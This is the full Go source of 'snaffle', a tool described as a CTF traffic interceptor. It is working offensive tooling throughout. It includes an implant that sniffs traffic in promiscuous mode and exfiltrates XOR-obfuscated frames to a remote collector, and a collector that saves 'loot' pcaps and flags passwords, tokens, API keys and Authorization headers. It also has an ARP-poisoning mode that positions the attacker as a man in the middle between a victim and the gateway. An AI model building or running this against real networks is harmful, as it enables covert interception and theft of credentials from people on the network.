// snaffle — CTF traffic interceptor.
//
// One binary, three modes:
//
//	sniff    run on the victim (or your MITM box): capture frames, exfil to collector
//	collect  run on the attacker: receive frames, write pcaps, print quick hits
//	arp      poison victim<->gateway ARP caches to position yourself as MITM
//
// Build: go mod init snaffle && go get github.com/gopacket/gopacket && go build -o snaffle .
// Needs root (CAP_NET_RAW/CAP_NET_ADMIN) and libpcap at runtime.
package main

import (
	"bufio"
	"bytes"
	"encoding/binary"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"log"
	"net"
	"os"
	"os/signal"
	"strings"
	"syscall"
	"time"

	"github.com/gopacket/gopacket"
	"github.com/gopacket/gopacket/layers"
	"github.com/gopacket/gopacket/pcap"
	"github.com/gopacket/gopacket/pcapgo"
)

const maxMsg = 8 << 20 // 8 MiB cap per frame

// ---------- wire protocol ----------
// every message: [4-byte BE total][2-byte BE hdrLen][hdr JSON][payload]
// first message is a hello (payload empty), subsequent ones carry raw frames.
// if -k is set, payload bytes are XOR'd with the key (symmetric on both sides).

type helloMsg struct {
	Host     string `json:"host"`
	Iface    string `json:"iface"`
	LinkType int    `json:"linktype"`
}

type pktMeta struct {
	Ts      int64 `json:"ts"`   // unix nano
	OrigLen int64 `json:"olen"` // original wire length
}

var xorKey []byte

func xorBytes(b []byte) {
	if len(xorKey) == 0 {
		return
	}
	for i := range b {
		b[i] ^= xorKey[i%len(xorKey)]
	}
}

func writeMsg(w io.Writer, hdr []byte, payload []byte) error {
	total := 6 + len(hdr) + len(payload)
	buf := make([]byte, 6, total)
	binary.BigEndian.PutUint32(buf[0:4], uint32(total))
	binary.BigEndian.PutUint16(buf[4:6], uint16(len(hdr)))
	buf = append(buf, hdr...)
	if len(payload) > 0 {
		p := make([]byte, len(payload))
		copy(p, payload)
		xorBytes(p)
		buf = append(buf, p...)
	}
	_, err := w.Write(buf)
	return err
}

func readMsg(r *bufio.Reader) (hdr []byte, payload []byte, err error) {
	var b4 [4]byte
	if _, err = io.ReadFull(r, b4[:]); err != nil {
		return
	}
	total := binary.BigEndian.Uint32(b4[:])
	if total < 6 || total > maxMsg {
		err = fmt.Errorf("bad frame size %d", total)
		return
	}
	var b2 [2]byte
	if _, err = io.ReadFull(r, b2[:]); err != nil {
		return
	}
	hl := int(binary.BigEndian.Uint16(b2[:]))
	rest := make([]byte, int(total)-6)
	if _, err = io.ReadFull(r, rest); err != nil {
		return
	}
	if hl > len(rest) {
		err = fmt.Errorf("bad header length")
		return
	}
	hdr, payload = rest[:hl], rest[hl:]
	xorBytes(payload) // symmetric: undoes encryption if -k set
	return
}

// ---------- main ----------

func main() {
	log.SetFlags(log.Ltime | log.Lmicroseconds)
	if len(os.Args) < 2 {
		usage()
		os.Exit(1)
	}
	switch os.Args[1] {
	case "sniff":
		runSniff(os.Args[2:])
	case "collect":
		runCollect(os.Args[2:])
	case "arp":
		runARP(os.Args[2:])
	case "ifaces":
		listIfaces()
	default:
		usage()
		os.Exit(1)
	}
}

func usage() {
	fmt.Fprintf(os.Stderr, `snaffle - CTF traffic interceptor

  ./snaffle collect    -l :4444 -o loot [-k xorkey]                # attacker side
  sudo ./snaffle sniff -i eth0 -a 10.10.14.2:4444 [-f "tcp or udp"] [-k xorkey] [-w local.pcap]
  sudo ./snaffle arp   -i eth0 -t <victim-ip> -g <gateway-ip>      # LAN MITM positioning
  ./snaffle ifaces                                                 # list interfaces
`)
}

func mustRoot() {
	if os.Geteuid() != 0 {
		log.Printf("[!] not root: capture will likely fail (need CAP_NET_RAW/CAP_NET_ADMIN, try sudo)")
	}
}

// ---------- sniff mode (implant) ----------

func runSniff(args []string) {
	fs := flag.NewFlagSet("sniff", flag.ExitOnError)
	iface := fs.String("i", "", "interface to capture on (default: auto-detect)")
	attacker := fs.String("a", "", "collector host:port (enables exfil)")
	filter := fs.String("f", "", "BPF filter, e.g. \"tcp port 80\"")
	snap := fs.Int("s", 65535, "snaplen")
	outPcap := fs.String("w", "", "also write raw frames to a local pcap")
	key := fs.String("k", "", "XOR key to obfuscate the exfil stream")
	fs.Parse(args)

	if *attacker == "" && *outPcap == "" {
		fmt.Fprintln(os.Stderr, "need -a collector:port and/or -w local.pcap")
		fs.Usage()
		os.Exit(1)
	}
	if *key != "" {
		xorKey = []byte(*key)
	}
	mustRoot()

	effFilter := autoExcludeAttacker(*filter, *attacker)
	log.Printf("[*] bpf filter: %q", effFilter)

	for {
		err := sniffOnce(*iface, *attacker, *outPcap, effFilter, int32(*snap))
		if err == nil {
			return
		}
		log.Printf("[-] sniff session ended: %v -- retrying in 3s", err)
		time.Sleep(3 * time.Second)
	}
}

// keeps our own exfil traffic out of the capture, otherwise -> feedback loop
func autoExcludeAttacker(bpf, attacker string) string {
	if attacker == "" {
		return bpf
	}
	host, _, err := net.SplitHostPort(attacker)
	if err != nil {
		host = attacker
	}
	ips, err := net.LookupIP(host)
	if err != nil || len(ips) == 0 {
		log.Printf("[!] cannot resolve attacker %q; own traffic may be captured (loop risk!)", host)
		return bpf
	}
	var nots []string
	for _, ip := range ips {
		if v4 := ip.To4(); v4 != nil {
			nots = append(nots, "not host "+v4.String())
		}
	}
	if len(nots) == 0 {
		return bpf
	}
	excl := "(" + strings.Join(nots, " and ") + ")"
	if bpf == "" {
		return excl
	}
	return "(" + bpf + ") and " + excl
}

func sniffOnce(ifaceName, attacker, outPcap, filter string, snaplen int32) error {
	if ifaceName == "" {
		var err error
		ifaceName, err = pickIface()
		if err != nil {
			return err
		}
	}
	log.Printf("[*] capturing on %s", ifaceName)

	ph, err := pcap.OpenLive(ifaceName, snaplen, true, pcap.BlockForever)
	if err != nil {
		return fmt.Errorf("pcap open %s: %w (root? libpcap?)", ifaceName, err)
	}
	defer ph.Close()

	if filter != "" {
		if err := ph.SetBPFFilter(filter); err != nil {
			return fmt.Errorf("bpf: %w", err)
		}
	}
	lt := ph.LinkType()

	var pw *pcapgo.Writer
	var pf *os.File
	if outPcap != "" {
		pf, err = os.Create(outPcap)
		if err != nil {
			return err
		}
		defer pf.Close()
		pw = pcapgo.NewWriter(pf)
		if err := pw.WriteFileHeader(uint32(snaplen), lt); err != nil {
			return err
		}
		log.Printf("[*] writing local pcap: %s", outPcap)
	}

	var conn net.Conn
	if attacker != "" {
		conn, err = net.DialTimeout("tcp", attacker, 5*time.Second)
		if err != nil {
			return fmt.Errorf("dial collector: %w", err)
		}
		defer conn.Close()
		if tc, ok := conn.(*net.TCPConn); ok {
			tc.SetNoDelay(true)
		}
		hello, _ := json.Marshal(helloMsg{Host: hostName(), Iface: ifaceName, LinkType: int(lt)})
		if err := writeMsg(conn, hello, nil); err != nil {
			return err
		}
		log.Printf("[+] exfil to %s", attacker)
	}

	src := gopacket.NewPacketSource(ph, lt)
	src.DecodeOptions = gopacket.DecodeOptions{Lazy: true, NoCopy: true}
	pkts := src.Packets()

	sigCh := make(chan os.Signal, 1)
	signal.Notify(sigCh, syscall.SIGINT, syscall.SIGTERM)
	defer signal.Stop(sigCh)

	n := 0
	for {
		select {
		case <-sigCh:
			log.Printf("[*] stopping (%d frames captured)", n)
			return nil
		case pkt, ok := <-pkts:
			if !ok {
				return fmt.Errorf("capture ended")
			}
			if pkt == nil {
				continue
			}
			data := pkt.Data()
			if len(data) == 0 {
				continue
			}
			n++
			ci := pkt.Metadata().CaptureInfo
			ts := ci.Timestamp
			if ts.IsZero() {
				ts = time.Now()
			}
			if pw != nil {
				_ = pw.WritePacket(gopacket.CaptureInfo{Timestamp: ts, CaptureLength: len(data), Length: ci.Length}, data)
			}
			if conn != nil {
				m, _ := json.Marshal(pktMeta{Ts: ts.UnixNano(), OrigLen: int64(ci.Length)})
				if err := writeMsg(conn, m, data); err != nil {
					return fmt.Errorf("exfil: %w", err)
				}
			}
		}
	}
}

func pickIface() (string, error) {
	if _, err := pcap.OpenLive("any", 1, false, time.Millisecond); err == nil {
		return "any", nil
	}
	devs, err := pcap.FindAllDevs()
	if err != nil {
		return "", err
	}
	for _, d := range devs {
		if d.Name == "lo" {
			continue
		}
		for _, a := range d.Addresses {
			if a.IP != nil && a.IP.To4() != nil {
				return d.Name, nil
			}
		}
	}
	return "", fmt.Errorf("no usable interface found; pass -i")
}

func hostName() string {
	h, err := os.Hostname()
	if err != nil {
		return "unknown"
	}
	return h
}

// ---------- collect mode (attacker) ----------

func runCollect(args []string) {
	fs := flag.NewFlagSet("collect", flag.ExitOnError)
	listen := fs.String("l", ":4444", "listen host:port")
	outDir := fs.String("o", "loot", "directory for pcaps")
	key := fs.String("k", "", "XOR key (must match implant)")
	fs.Parse(args)
	if *key != "" {
		xorKey = []byte(*key)
	}

	if err := os.MkdirAll(*outDir, 0o700); err != nil {
		log.Fatal(err)
	}
	ln, err := net.Listen("tcp", *listen)
	if err != nil {
		log.Fatal(err)
	}
	log.Printf("[+] collector listening on %s, pcaps -> %s/", *listen, *outDir)
	for {
		c, err := ln.Accept()
		if err != nil {
			log.Printf("[-] accept: %v", err)
			continue
		}
		go handleImplant(c, *outDir)
	}
}

func handleImplant(conn net.Conn, outDir string) {
	defer conn.Close()
	r := bufio.NewReaderSize(conn, 1<<20)

	hdr, payload, err := readMsg(r)
	if err != nil {
		log.Printf("[-] %s: hello: %v", conn.RemoteAddr(), err)
		return
	}
	var hello helloMsg
	if err := json.Unmarshal(hdr, &hello); err != nil {
		log.Printf("[-] %s: bad hello: %v", conn.RemoteAddr(), err)
		return
	}
	if len(payload) != 0 {
		log.Printf("[!] %s: unexpected payload in hello", conn.RemoteAddr())
	}

	lt := layers.LinkType(hello.LinkType)
	fname := fmt.Sprintf("%s/%s-%s-%d.pcap", outDir, sanitize(hello.Host), sanitize(conn.RemoteAddr().String()), time.Now().Unix())
	f, err := os.Create(fname)
	if err != nil {
		log.Printf("[-] create %s: %v", fname, err)
		return
	}
	defer f.Close()
	w := pcapgo.NewWriter(f)
	if err := w.WriteFileHeader(65535, lt); err != nil {
		log.Printf("[-] pcap header: %v", err)
		return
	}
	log.Printf("[+] implant %s up: host=%s iface=%s linktype=%d -> %s",
		conn.RemoteAddr(), hello.Host, hello.Iface, hello.LinkType, fname)

	for {
		hdr, payload, err := readMsg(r)
		if err != nil {
			if err == io.EOF || err == io.ErrUnexpectedEOF {
				log.Printf("[-] implant %s gone", conn.RemoteAddr())
			} else {
				log.Printf("[-] implant %s: %v", conn.RemoteAddr(), err)
			}
			return
		}
		var m pktMeta
		if err := json.Unmarshal(hdr, &m); err != nil {
			log.Printf("[-] bad meta: %v", err)
			continue
		}
		if len(payload) == 0 {
			continue
		}
		ts := time.Now()
		if m.Ts != 0 {
			ts = time.Unix(0, m.Ts)
		}
		olen := int(m.OrigLen)
		if olen <= 0 || olen > len(payload) {
			olen = len(payload)
		}
		if err := w.WritePacket(gopacket.CaptureInfo{Timestamp: ts, CaptureLength: len(payload), Length: olen}, payload); err != nil {
			log.Printf("[-] pcap write: %v", err)
		}
		inspect(payload, lt)
	}
}

// ---------- quick-hit highlighting ----------

var credKeys = [][]byte{
	[]byte("password"), []byte("passwd"), []byte("pass="), []byte("pwd="),
	[]byte("username"), []byte("user="), []byte("login"), []byte("authorization"),
	[]byte("token"), []byte("secret"), []byte("api_key"), []byte("apikey"),
	[]byte("flag{"),
}

var httpMethods = [][]byte{
	[]byte("GET "), []byte("POST "), []byte("PUT "), []byte("PATCH "),
	[]byte("DELETE "), []byte("HEAD "), []byte("OPTIONS "), []byte("CONNECT "),
}

func inspect(frame []byte, lt layers.LinkType) {
	p := gopacket.NewPacket(frame, lt, gopacket.DecodeOptions{Lazy: true, NoCopy: true})

	nl := p.NetworkLayer()
	tl := p.TransportLayer()
	if nl == nil || tl == nil {
		return
	}
	ns, nd := nl.NetworkFlow().Endpoints()
	ts, td := tl.TransportFlow().Endpoints()
	src := fmt.Sprintf("%v:%v", ns, ts)
	dst := fmt.Sprintf("%v:%v", nd, td)

	al := p.ApplicationLayer()
	if al == nil {
		return
	}
	payload := al.Payload()
	if len(payload) < 6 {
		return
	}

	// DNS queries (useful for exfil detection too)
	if udp, ok := tl.(*layers.UDP); ok && (udp.SrcPort == 53 || udp.DstPort == 53) {
		var dns layers.DNS
		if err := dns.DecodeFromBytes(al.LayerContents(), gopacket.NilDecodeFeedback); err == nil && len(dns.Questions) > 0 {
			names := make([]string, 0, len(dns.Questions))
			for _, q := range dns.Questions {
				names = append(names, string(q.Name))
			}
			log.Printf("[dns] %s -> %s | %s", src, dst, strings.Join(names, ","))
		}
		return
	}

	// HTTP request lines
	for _, m := range httpMethods {
		if bytes.HasPrefix(payload, m) {
			i := bytes.IndexByte(payload, '\n')
			if i < 0 {
				i = len(payload)
			}
			log.Printf("[http] %s -> %s | %s", src, dst, printable(payload[:i]))
			break
		}
	}

	// TLS SNI
	if sni := extractSNI(payload); sni != "" {
		log.Printf("[tls] %s -> %s | SNI=%s", src, dst, sni)
		return
	}

	// credential-ish keywords
	low := bytes.ToLower(payload)
	for _, k := range credKeys {
		i := bytes.Index(low, k)
		if i < 0 {
			continue
		}
		start := bytes.LastIndexByte(payload[:i], '\n') + 1
		end := bytes.IndexByte(payload[i:], '\n')
		if end < 0 {
			end = len(payload)
		} else {
			end += i
		}
		log.Printf("[hit %q] %s -> %s | %s", k, src, dst, printable(payload[start:end]))
		break
	}
}

// minimal TLS ClientHello SNI parser (record must start at payload[0])
func extractSNI(p []byte) string {
	if len(p) < 44 || p[0] != 0x16 || p[1] != 0x03 || p[5] != 0x01 {
		return ""
	}
	sidLen := int(p[43])
	i := 44 + sidLen
	if i+2 > len(p) {
		return ""
	}
	csLen := int(binary.BigEndian.Uint16(p[i : i+2]))
	i += 2 + csLen
	if i+1 > len(p) {
		return ""
	}
	i += int(p[i]) + 1 // compression methods
	if i+2 > len(p) {
		return ""
	}
	extLen := int(binary.BigEndian.Uint16(p[i : i+2]))
	i += 2
	end := i + extLen
	for i+4 <= end && i+4 <= len(p) {
		et := binary.BigEndian.Uint16(p[i : i+2])
		el := int(binary.BigEndian.Uint16(p[i+2 : i+4]))
		i += 4
		if et == 0x0000 { // server_name
			if i+5+int(binary.BigEndian.Uint16(p[i+3:i+5])) <= len(p) {
				nameLen := int(binary.BigEndian.Uint16(p[i+3 : i+5]))
				return string(p[i+5 : i+5+nameLen])
			}
			return ""
		}
		i += el
	}
	return ""
}

func printable(b []byte) string {
	var out strings.Builder
	for i, c := range b {
		if i >= 140 {
			out.WriteString("...")
			break
		}
		if c == '\t' || (c >= 0x20 && c < 0x7f) {
			out.WriteByte(c)
		} else {
			out.WriteByte('·')
		}
	}
	return out.String()
}

func sanitize(s string) string {
	return strings.Map(func(r rune) rune {
		if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') || r == '.' || r == '-' || r == '_' {
			return r
		}
		return '_'
	}, s)
}

func listIfaces() {
	devs, err := pcap.FindAllDevs()
	if err != nil {
		log.Fatal(err)
	}
	for _, d := range devs {
		addrs := []string{}
		for _, a := range d.Addresses {
			if a.IP != nil {
				addrs = append(addrs, a.IP.String())
			}
		}
		fmt.Printf("%-16s %s\n", d.Name, strings.Join(addrs, ", "))
	}
}

// ---------- arp mode (LAN MITM positioning) ----------

func runARP(args []string) {
	fs := flag.NewFlagSet("arp", flag.ExitOnError)
	ifaceName := fs.String("i", "", "interface (default: auto-detect)")
	victim := fs.String("t", "", "victim IP")
	gw := fs.String("g", "", "gateway IP to impersonate")
	period := fs.Duration("p", 2*time.Second, "poison interval")
	fs.Parse(args)
	if *victim == "" || *gw == "" {
		fmt.Fprintln(os.Stderr, "need -t <victim-ip> and -g <gateway-ip>")
		fs.Usage()
		os.Exit(1)
	}
	if *ifaceName == "" {
		var err error
		ifaceName2, err := pickIface()
		if err != nil {
			log.Fatal(err)
		}
		*ifaceName = ifaceName2
	}
	mustRoot()

	iff, err := net.InterfaceByName(*ifaceName)
	if err != nil {
		log.Fatalf("iface %s: %v", *ifaceName, err)
	}
	myMAC := iff.HardwareAddr
	var myIP net.IP
	if addrs, err := iff.Addrs(); err == nil {
		for _, a := range addrs {
			if ipn, ok := a.(*net.IPNet); ok && ipn.IP.To4() != nil {
				myIP = ipn.IP.To4()
				break
			}
		}
	}
	if myIP == nil {
		log.Fatalf("no IPv4 address on %s", *ifaceName)
	}

	victimIP := net.ParseIP(*victim).To4()
	gwIP := net.ParseIP(*gw).To4()
	if victimIP == nil || gwIP == nil {
		log.Fatal("bad IPs")
	}

	h, err := pcap.OpenLive(*ifaceName, 65535, false, pcap.BlockForever)
	if err != nil {
		log.Fatalf("pcap: %v", err)
	}
	defer h.Close()

	log.Printf("[*] resolving victim %s ...", victimIP)
	victimMAC, err := resolveMAC(*ifaceName, myMAC, myIP, victimIP)
	if err != nil {
		log.Fatalf("victim: %v", err)
	}
	log.Printf("[*] resolving gateway %s ...", gwIP)
	gwMAC, err := resolveMAC(*ifaceName, myMAC, myIP, gwIP)
	if err != nil {
		log.Fatalf("gateway: %v", err)
	}
	log.Printf("[+] victim %s @ %s | gw %s @ %s | me %s @ %s", victimIP, victimMAC, gwIP, gwMAC, myIP, myMAC)
	log.Printf("[!] enable forwarding now: sysctl -w net.ipv4.ip_forward=1")

	stop := make(chan os.Signal, 1)
	signal.Notify(stop, syscall.SIGINT, syscall.SIGTERM)

	poison := func() {
		// victim: "gateway is at me"
		sendARP(h, myMAC, victimMAC, gwIP, myMAC, victimIP, victimMAC, layers.ARPReply)
		// gateway: "victim is at me"
		sendARP(h, myMAC, gwMAC, victimIP, myMAC, gwIP, gwMAC, layers.ARPReply)
	}
	poison()
	log.Printf("[+] poisoning %s <-> %s ; Ctrl-C to restore", victimIP, gwIP)

	t := time.NewTicker(*period)
	defer t.Stop()
	for {
		select {
		case <-t.C:
			poison()
		case <-stop:
			log.Printf("[*] restoring ARP caches ...")
			for i := 0; i < 5; i++ {
				sendARP(h, myMAC, victimMAC, gwIP, gwMAC, victimIP, victimMAC, layers.ARPReply)
				sendARP(h, myMAC, gwMAC, victimIP, victimMAC, gwIP, gwMAC, layers.ARPReply)
				time.Sleep(200 * time.Millisecond)
			}
			log.Printf("[+] restored, bye")
			return
		}
	}
}

func sendARP(h *pcap.Handle, ethSrc, ethDst net.HardwareAddr, senderIP net.IP, senderMAC net.HardwareAddr, targetIP net.IP, targetMAC net.HardwareAddr, op uint16) {
	eth := &layers.Ethernet{
		EthernetType: layers.EthernetTypeARP,
		SrcMAC:       ethSrc,
		DstMAC:       ethDst,
	}
	arp := &layers.ARP{
		AddrType:          layers.LinkTypeEthernet,
		Protocol:          layers.EthernetTypeIPv4,
		HwAddressSize:     6,
		ProtAddressSize:   4,
		Operation:         op,
		SourceHwAddress:   senderMAC,
		SourceProtAddress: senderIP,
		DstHwAddress:      targetMAC,
		DstProtAddress:    targetIP,
	}
	buf := gopacket.NewSerializeBuffer()
	opts := gopacket.SerializeOptions{FixLengths: true}
	if err := gopacket.SerializeLayers(buf, opts, eth, arp); err != nil {
		return
	}
	h.WritePacketData(buf.Bytes())
}

func resolveMAC(ifaceName string, myMAC net.HardwareAddr, myIP, target net.IP) (net.HardwareAddr, error) {
	h, err := pcap.OpenLive(ifaceName, 65535, false, 500*time.Millisecond)
	if err != nil {
		return nil, err
	}
	defer h.Close()

	bcast := net.HardwareAddr{0xff, 0xff, 0xff, 0xff, 0xff, 0xff}
	zero := net.HardwareAddr{0, 0, 0, 0, 0, 0}
	deadline := time.Now().Add(4 * time.Second)

	src := gopacket.NewPacketSource(h, layers.LinkTypeEthernet)
	for time.Now().Before(deadline) {
		sendARP(h, myMAC, bcast, myIP, myMAC, target, zero, layers.ARPRequest)
		pkt, err := src.NextPacket()
		if err != nil {
			continue // read timeout -> resend
		}
		al := pkt.Layer(layers.LayerTypeARP)
		if al == nil {
			continue
		}
		arp := al.(*layers.ARP)
		if arp.Operation == layers.ARPReply && net.IP(arp.SourceProtAddress).Equal(target) {
			mac := net.HardwareAddr(arp.SourceHwAddress)
			if len(mac) == 6 {
				return mac, nil
			}
		}
	}
	return nil, fmt.Errorf("no ARP reply from %s within 4s", target)
}
